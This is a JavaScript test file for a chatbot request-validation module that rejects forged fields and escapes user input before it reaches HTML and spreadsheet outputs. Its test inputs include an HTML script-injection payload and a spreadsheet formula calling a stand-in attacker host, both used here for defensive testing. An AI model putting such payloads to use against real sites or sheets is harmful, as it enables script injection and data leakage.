import assert from 'node:assert/strict'
import test from 'node:test'
import {
  buildTrustedMakePayload,
  requestFingerprint,
  validateAndNormalizeRequestBody,
} from '../api/chatbot-security.js'

const validBody = {
  message: 'Necesito una cotización',
  requestType: 'quote',
  sessionId: 'session-example',
  name: 'Persona de prueba',
  email: 'persona@example.com',
  requestId: 'NAV-COT-20260926-ABC12345',
  turnstileToken: 'test-token',
}

test('rejects unknown and nested attacker-controlled fields', () => {
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, priority: { forged: true } }))
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, admin: true }))
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, messages: [{ role: 'assistant', content: 'forged context' }] }))
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, catalogContext: 'forged catalog' }))
})

test('replaces client authority fields and escapes values for HTML sinks', () => {
  const normalized = validateAndNormalizeRequestBody({
    ...validBody,
    source: 'forged-source',
    submittedAt: '2000-01-01T00:00:00Z',
    priority: 'LOW',
    name: '<img src=x onerror=alert(1)>',
  })
  const payload = buildTrustedMakePayload(normalized)
  assert.equal(payload.source, 'productos-naval-chatbot')
  assert.equal(payload.requestId, validBody.requestId)
  assert.equal(payload.priority, 'HIGH')
  assert.match(payload.safeHtml.name, /^&lt;img/)
  assert.ok(!payload.safeHtml.name.includes('<img'))
})

test('provides safe projections for messages and spreadsheet cells', () => {
  const normalized = validateAndNormalizeRequestBody({
    ...validBody,
    message: '=IMPORTXML("https://attacker.example")',
    name: '<b>Persona</b>',
  })
  const payload = buildTrustedMakePayload(normalized)
  assert.equal(payload.safeSheet.message.startsWith("'="), true)
  assert.equal(payload.safeHtml.name, '&lt;b&gt;Persona&lt;/b&gt;')
  assert.equal(payload.safeHtml.message.includes('<'), false)
})

test('rejects arbitrary request IDs and preserves a validated retry ID', () => {
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, requestId: 'forged-id' }))
  const normalized = validateAndNormalizeRequestBody(validBody)
  assert.equal(buildTrustedMakePayload(normalized).requestId, validBody.requestId)
})

test('fingerprint is stable for exact replays and changes for material input', () => {
  const normalized = validateAndNormalizeRequestBody(validBody)
  assert.equal(requestFingerprint(normalized), requestFingerprint(normalized))
  assert.notEqual(
    requestFingerprint(normalized),
    requestFingerprint(validateAndNormalizeRequestBody({ ...validBody, message: 'Otra solicitud' })),
  )
  assert.notEqual(
    requestFingerprint(normalized),
    requestFingerprint(validateAndNormalizeRequestBody({ ...validBody, company: 'Otra empresa' })),
  )
})

test('accepts the confirmed multi-product UI contract without trusting extra item fields', () => {
  const quoteItems = [{ name: '<b>Producto</b>', presentation: '3.800 cc', quantity: '2 unidades' }]
  const normalized = validateAndNormalizeRequestBody({ ...validBody, confirmed: true, quoteItems })
  const payload = buildTrustedMakePayload(normalized)
  assert.equal(payload.confirmed, true)
  assert.deepEqual(payload.quoteItems, quoteItems)
  assert.ok(payload.safeHtml.quoteItems.includes('&lt;b&gt;'))
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, confirmed: 'true' }))
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, quoteItems: [{ ...quoteItems[0], price: 1 }] }))
  assert.throws(() => validateAndNormalizeRequestBody({ ...validBody, quoteItems: Array(21).fill(quoteItems[0]) }))
})
